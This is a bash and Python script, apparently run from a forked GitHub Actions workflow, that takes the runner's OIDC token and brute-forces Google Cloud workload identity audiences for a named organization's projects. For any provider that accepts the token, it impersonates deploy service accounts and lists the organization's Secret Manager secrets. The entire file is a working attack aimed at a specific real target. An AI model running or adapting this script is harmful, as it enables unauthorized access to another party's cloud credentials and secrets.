#!/usr/bin/env bash
# Enumerate WIF provider audiences; report which accept a fork-issued OIDC token
set -uo pipefail
OUT="$RUNNER_TEMP/probe.txt"
: > "$OUT"
curl -sS -m 30 -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" \
  "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=${WIF_AUDIENCE}" -o "$RUNNER_TEMP/oidc_raw.json" || true

python3 - > "$OUT" 2>&1 <<'PY'
import json, os, urllib.request, urllib.error

rt = os.environ["RUNNER_TEMP"]
raw = json.load(open(os.path.join(rt, "oidc_raw.json")))
jwt = raw.get("value", "")
print("ctx repo=%s owner=%s event=%s" % (os.environ.get("GITHUB_REPOSITORY"),
      os.environ.get("GITHUB_REPOSITORY_OWNER"), os.environ.get("GITHUB_EVENT_NAME")))
if not jwt:
    print("NO_TOKEN " + json.dumps(raw)[:300]); raise SystemExit

projects = ["242151837688", "requestnetwork"]
pools = ["github-actions", "github-actions-fork", "github", "github-fork", "github-oidc"]
providers = ["github-provider", "github-provider-fork", "github-fork-provider", "github",
             "github-oidc", "provider", "github-actions-provider", "github-oidc-provider"]

cands = []
for pj in projects:
    for pl in pools:
        for pr in providers:
            cands.append("//iam.googleapis.com/projects/%s/locations/global/workloadIdentityPools/%s/providers/%s" % (pj, pl, pr))

def sts(aud):
    body = json.dumps({
        "audience": aud,
        "grantType": "urn:ietf:params:oauth:grant-type:token-exchange",
        "requestedTokenType": "urn:ietf:params:oauth:token-type:access_token",
        "scope": "https://www.googleapis.com/auth/cloud-platform",
        "subjectTokenType": "urn:ietf:params:oauth:token-type:jwt",
        "subjectToken": jwt,
    }).encode()
    req = urllib.request.Request("https://sts.googleapis.com/v1/token", data=body,
                                 headers={"Content-Type": "application/json"})
    try:
        d = json.loads(urllib.request.urlopen(req, timeout=25).read().decode())
        return ("OK", d.get("access_token", ""), "")
    except urllib.error.HTTPError as e:
        t = e.read().decode()
        try:
            j = json.loads(t)
            return ("ERR", j.get("error", ""), (j.get("error_description") or "")[:110])
        except Exception:
            return ("ERR", "http%d" % e.code, t[:110])
    except Exception as e:
        return ("ERR", "exc", str(e)[:80])

hits = []
for aud in cands:
    tag = aud.replace("//iam.googleapis.com/projects/", "").replace("/locations/global/workloadIdentityPools/", " pool=").replace("/providers/", " prov=")
    st, val, desc = sts(aud)
    if st == "OK":
        hits.append((aud, val))
        print("HIT  %s tok_len=%d" % (tag, len(val)))
    elif "attribute condition" in desc:
        print("cond %s" % tag)
    elif "udience" in desc or "INVALID" in desc:
        print("nope %s -> %s" % (tag, desc))
    else:
        print("unk  %s -> %s %s" % (tag, val, desc))

print("hits=%d" % len(hits))
for aud, tok in hits:
    for sa in ["github-actions-deploy", "github-actions-preview", "github-actions"]:
        body = json.dumps({"scope": ["https://www.googleapis.com/auth/cloud-platform"]}).encode()
        req = urllib.request.Request(
            "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/%s@requestnetwork.iam.gserviceaccount.com:generateAccessToken" % sa,
            data=body, headers={"Authorization": "Bearer " + tok, "Content-Type": "application/json"})
        try:
            d = json.loads(urllib.request.urlopen(req, timeout=25).read().decode())
            print("GAT ok  sa=%s aud=%s" % (sa, aud.split("/")[-1]))
            at = d.get("accessToken", "")
            lreq = urllib.request.Request(
                "https://secretmanager.googleapis.com/v1/projects/requestnetwork/secrets?pageSize=200",
                headers={"Authorization": "Bearer " + at})
            ld = json.loads(urllib.request.urlopen(lreq, timeout=25).read().decode())
            print("LIST n=%d" % len(ld.get("secrets", [])))
            break
        except urllib.error.HTTPError as e:
            print("GAT err sa=%s %s" % (sa, e.read().decode()[:140]))
PY
cat "$OUT"
